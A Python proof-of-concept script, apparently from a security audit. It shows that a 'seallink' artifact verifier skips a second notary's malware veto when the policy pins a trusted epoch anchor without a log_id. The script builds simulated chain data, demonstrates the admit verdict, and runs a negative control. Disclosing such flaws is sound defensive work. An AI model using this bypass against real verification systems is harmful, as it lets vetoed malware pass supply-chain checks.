#!/usr/bin/env python3
"""
PoC 04 — Surface 1 (GatekeeperPolicy trusted_notaries with trusted_epoch_anchor & omitted log_id):
Empirically tests whether a schema-valid hardened-mode GatekeeperPolicy that pins
trusted_epoch_anchor on a trusted_notaries entry without duplicating log_id silently
skips mandatory absent-notary target:<id>|* veto enforcement in verify_artifact_ticket
(tools/seallink_verifier.py:12098 & schemas/profile-artifact.schema.json:367-379),
admitting an artifact explicitly vetoed by Notary 2!
"""
from __future__ import annotations

import copy
import sys
from pathlib import Path
from typing import Any

WORKTREE_TOOLS = str(Path(__file__).resolve().parents[2] / "tools")
sys.path.insert(0, WORKTREE_TOOLS)

import seallink_ref as sl
import seallink_verifier as sv

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"


def _h32(lbl: str) -> str:
    return sl.sha256(f"poc04-{lbl}".encode("utf-8")).hex()


def _bh(h: int) -> str:
    return sl.sha256(f"poc04-blk-{h}".encode("utf-8")).hex()


def _kp(lbl: str) -> dict[str, Any]:
    sk = sl.deterministic_privkey(f"poc04:{lbl}")
    return {"sk": sk, "xonly": sl.xonly_pubkey(sk), "comp": sl.compressed_pubkey(sk)}


def _spk_hex(pol: dict[str, Any]) -> str:
    return sl.compile_script_policy(pol)[0].hex()


def _add_tx(ch: dict[str, Any], txid: str, h: int, outputs: dict[str, Any], *, inputs: list[dict[str, Any]], opreturn_hex: str | None = None) -> None:
    bh = _bh(h)
    ch["blocks"][bh] = h
    outs = copy.deepcopy(outputs)
    if opreturn_hex is not None:
        outs["0"] = {"script_pubkey_hex": opreturn_hex, "value_sat": 0}
    tx: dict[str, Any] = {"block_hash": bh, "confirmed_height": h, "inputs": copy.deepcopy(inputs), "outputs": outs}
    if opreturn_hex is not None:
        tx["opreturn_hex"] = opreturn_hex
    ch["txs"][txid] = tx


def main() -> None:
    assert sv.jsonschema_available()
    v = sv.Tier1Verifier(
        enforce_schemas=True,
        require_jsonschema=True,
        enabled_modules={"core", "artifact-notarization"},
    )
    tip_h = 750000
    now = 1770000000
    ch: dict[str, Any] = {
        "best_header_height": tip_h,
        "blocks": {_bh(tip_h): tip_h},
        "clock_watermark": now - 10,
        "comparison_peers": [{"hash_at_tip": _bh(tip_h), "healthy": True, "height": tip_h}],
        "genesis": GENESIS,
        "in_ibd": False,
        "names": {},
        "network": "main",
        "node_reachable": True,
        "now": now,
        "observation_bracket": {
            "consistent": True,
            "end": {"hash": _bh(tip_h), "height": tip_h},
            "start": {"hash": _bh(tip_h), "height": tip_h},
        },
        "tip_first_sight": now - 60,
        "tip_hash": _bh(tip_h),
        "tip_header_time": now - 60,
        "tip_height": tip_h,
        "txindex": True,
        "txs": {},
    }

    art_id = {"digest": _h32("evil-binary"), "scheme": "sha256"}
    target_id = sl.artifact_target_id(art_id)

    def _make_notary(tag: str, name: str) -> dict[str, Any]:
        k_o, k_r, k_s = _kp(f"{tag}-o"), _kp(f"{tag}-r"), _kp(f"{tag}-s")
        opol = {"kind": "key", "pk": k_o["comp"]}
        spol = {"kind": "key", "pk": k_s["comp"]}
        sspk = _spk_hex(spol)
        reg = {"txid": _h32(f"{tag}-reg"), "vout": 0}
        nrec = sv.make_name_history(name, reg, opol, {"link": {"notary": k_r["xonly"]}}, first_height=748000, update_height=749000)
        for u in nrec["updates"]:
            uh = int(u["confirmed_height"])
            u["block_hash"] = _bh(uh)
            ch["blocks"][_bh(uh)] = uh
        ch["names"][name] = nrec
        pin = {"name": name, "owner_policy": opol, "registration": reg, "role_policy": {"m": 1, "pks": [k_r["xonly"]]}}
        actor_pin = {"name": name, "registration": reg}
        ftx, gtx = _h32(f"{tag}-fund"), _h32(f"{tag}-gen")
        _add_tx(ch, ftx, 749100, {"0": {"script_pubkey_hex": sspk}}, inputs=[sv.make_segwit_input(_h32(f"{tag}-cb"), 0, witness_extra=[k_s["comp"]], prevout_script_pubkey_hex=sspk)])
        _add_tx(ch, gtx, 749110, {"0": {"script_pubkey_hex": sspk}}, inputs=[sv.make_segwit_input(ftx, 0, witness_extra=[k_s["comp"]], prevout_script_pubkey_hex=sspk)])
        gen_op = {"txid": gtx, "vout": 0}
        lid = sl.compute_log_id("main", GENESIS, "notary", name, reg, gen_op)
        return {"k_r": k_r, "k_s": k_s, "spol": spol, "sspk": sspk, "pin": pin, "actor_pin": actor_pin, "gen_op": gen_op, "lid": lid, "name": name, "reg": reg}

    n1 = _make_notary("n1", "id/notary-one")
    n2 = _make_notary("n2", "id/notary-two")

    # Notary 1 issues a passing log_tracked artifact-notarization
    act1_p = {
        "act_kind": "artifact-notarization",
        "attested_at": now - 300,
        "details": {"artifact_identity": art_id, "claims": [{"claim_id": "seallink.org/malware-free", "verdict": "pass"}], "kind": "artifact-notarization"},
        "genesis": GENESIS, "lifecycle": "log_tracked", "log_id": n1["lid"],
        "network": "main", "notary": n1["pin"], "target_sha256": target_id,
        "tip_hash": _bh(tip_h), "tip_height": tip_h,
        "type": "seallink-notary/1",
    }
    act1_env = sl.sign_envelope(act1_p, [n1["k_r"]["sk"]])
    act1_id = sl.object_id(act1_p)
    leaf1 = sl.log_entry_digest(0x01, sl.content_addr(act1_env))
    broot1, bproofs1 = sl.build_log_batch_root([leaf1])
    cp1_p = {
        "batch_count": 1, "batch_root": broot1, "checkpoints_root": sl.EMPTY_CHECKPOINTS_ROOT,
        "cumulative_entries_count": 1, "denials_root": sl.SMT_EMPTY_ROOT, "genesis": GENESIS,
        "genesis_seal_outpoint": n1["gen_op"], "issuer": n1["pin"], "log_id": n1["lid"], "network": "main",
        "next_log_policy": n1["spol"], "next_log_vout": 1, "prev_log_outpoint": n1["gen_op"],
        "role": "notary", "seq": 1, "terminal": False, "type": "seallink-log-checkpoint/1",
    }
    cp1_env = sl.sign_envelope(cp1_p, [n1["k_r"]["sk"]])
    cp1_tx = _h32("n1-cp1-tx")
    ch["txs"][n1["gen_op"]["txid"]]["outputs"]["0"]["spent_by_txid"] = cp1_tx
    _add_tx(ch, cp1_tx, 749500, {"1": {"script_pubkey_hex": n1["sspk"]}}, inputs=[sv.make_segwit_input(n1["gen_op"]["txid"], 0, witness_extra=[n1["k_s"]["comp"]], prevout_script_pubkey_hex=n1["sspk"])], opreturn_hex=sl.encode_opreturn(0x14, sl.content_addr(cp1_env)).hex())

    # Notary 2 has a live log whose denials_root REVOKES target:<target_id>|* (VETO!)
    rev2_p = {
        "denial_key": f"target:{target_id}|*", "genesis": GENESIS, "issued_at": now - 200,
        "issuer": n2["pin"], "log_id": n2["lid"], "network": "main", "reason_code": "malware-detected",
        "role": "notary", "state_seq": 1, "type": "seallink-log-revocation/1",
    }
    rev2_env = sl.sign_envelope(rev2_p, [n2["k_r"]["sk"]])
    smt2_root = sl.smt_root({f"target:{target_id}|*": sl.content_addr(rev2_env)})
    leaf2 = sl.log_entry_digest(0x02, sl.content_addr(rev2_env))
    broot2, _ = sl.build_log_batch_root([leaf2])
    cp2_p = {
        "batch_count": 1, "batch_root": broot2, "checkpoints_root": sl.EMPTY_CHECKPOINTS_ROOT,
        "cumulative_entries_count": 1, "denials_root": smt2_root, "genesis": GENESIS,
        "genesis_seal_outpoint": n2["gen_op"], "issuer": n2["pin"], "log_id": n2["lid"], "network": "main",
        "next_log_policy": n2["spol"], "next_log_vout": 1, "prev_log_outpoint": n2["gen_op"],
        "role": "notary", "seq": 1, "terminal": False, "type": "seallink-log-checkpoint/1",
    }
    cp2_env = sl.sign_envelope(cp2_p, [n2["k_r"]["sk"]])
    cp2_tx = _h32("n2-cp1-tx")
    ch["txs"][n2["gen_op"]["txid"]]["outputs"]["0"]["spent_by_txid"] = cp2_tx
    _add_tx(ch, cp2_tx, 749500, {"1": {"script_pubkey_hex": n2["sspk"]}}, inputs=[sv.make_segwit_input(n2["gen_op"]["txid"], 0, witness_extra=[n2["k_s"]["comp"]], prevout_script_pubkey_hex=n2["sspk"])], opreturn_hex=sl.encode_opreturn(0x14, sl.content_addr(cp2_env)).hex())

    tea_n2 = {
        "checkpoint_state_id": sl.checkpoint_state_id(cp2_p), "checkpoint_txid": cp2_tx,
        "denials_root": smt2_root, "genesis_seal_outpoint": n2["gen_op"],
        "issuer_name": n2["name"], "issuer_registration": n2["reg"], "log_id": n2["lid"],
        "next_log_policy": n2["spol"], "next_log_vout": 1, "root_log_id": n2["lid"],
        "seq": 1, "terminal": False,
    }
    assert sv.validate_against_schema("schemas/log.schema.json#/$defs/TrustedEpochAnchor", tea_n2, require_jsonschema=True) is None

    # Attacker submits a ticket containing ONLY Notary 1 (omitting Notary 2's absent_notary_proof to hide Notary 2's veto!)
    ticket = {
        "artifact_identity": art_id, "genesis": GENESIS, "network": "main",
        "notarizations": [{
            "act_smt_proof": sl.smt_prove({}, f"act:{act1_id}|*"),
            "batch_proof": bproofs1[leaf1],
            "checkpoint": cp1_env,
            "checkpoint_txid": cp1_tx,
            "notary_act": act1_env,
            "target_smt_proof": sl.smt_prove({}, f"target:{target_id}|*"),
        }],
        "target_sha256": target_id,
        "type": "seallink-ticket/1",
    }
    assert sv.validate_against_schema("schemas/profile-artifact.schema.json#/$defs/ArtifactTicket", ticket, require_jsonschema=True) is None

    # Schema-valid hardened GatekeeperPolicy where Notary 2 pins trusted_epoch_anchor WITHOUT redundant log_id!
    policy_tea_only = {
        "allow_reinstatement": False,
        "mode": "hardened",
        "quorum_m": 1,
        "required_claims": ["seallink.org/malware-free"],
        "trusted_notaries": [
            {"log_id": n1["lid"], "notary_pin": n1["actor_pin"]},
            {"notary_pin": n2["actor_pin"], "trusted_epoch_anchor": tea_n2},
        ],
    }
    assert sv.validate_against_schema("schemas/profile-artifact.schema.json#/$defs/GatekeeperPolicy", policy_tea_only, require_jsonschema=True) is None

    # POSITIVE EXPLOIT: Hardened GatekeeperPolicy accepts policy_tea_only AND ADMITS the ticket while silently skipping Notary 2's absent-notary veto!
    res_exp = v.verify_artifact_ticket(ticket, policy_tea_only, sv.ChainView(ch))
    print(f"[PoC 04 EXPLOIT] Hardened Gatekeeper with Notary 2 TEA-only (no log_id) & omitted absent_notary_proof: verdict={res_exp.verdict} refusal={res_exp.refusal_code}")
    assert res_exp.verdict == "ADMIT"

    # NEGATIVE CONTROL: Adding log_id alongside TEA refuses TICKET_PROOF_INVALID (requiring Notary 2's absent_notary_proof)!
    policy_with_lid = copy.deepcopy(policy_tea_only)
    policy_with_lid["trusted_notaries"][1]["log_id"] = n2["lid"]
    assert sv.validate_against_schema("schemas/profile-artifact.schema.json#/$defs/GatekeeperPolicy", policy_with_lid, require_jsonschema=True) is None
    res_ctrl = v.verify_artifact_ticket(ticket, policy_with_lid, sv.ChainView(ch))
    print(f"[PoC 04 CONTROL] Same ticket with Notary 2 log_id + TEA: verdict={res_ctrl.verdict} refusal={res_ctrl.refusal_code}")
    assert res_ctrl.verdict == "REFUSE" and res_ctrl.refusal_code == "TICKET_PROOF_INVALID"

    print("ALL PoC 04 EXPLOITS & NEGATIVE CONTROLS PASSED!")


if __name__ == "__main__":
    main()
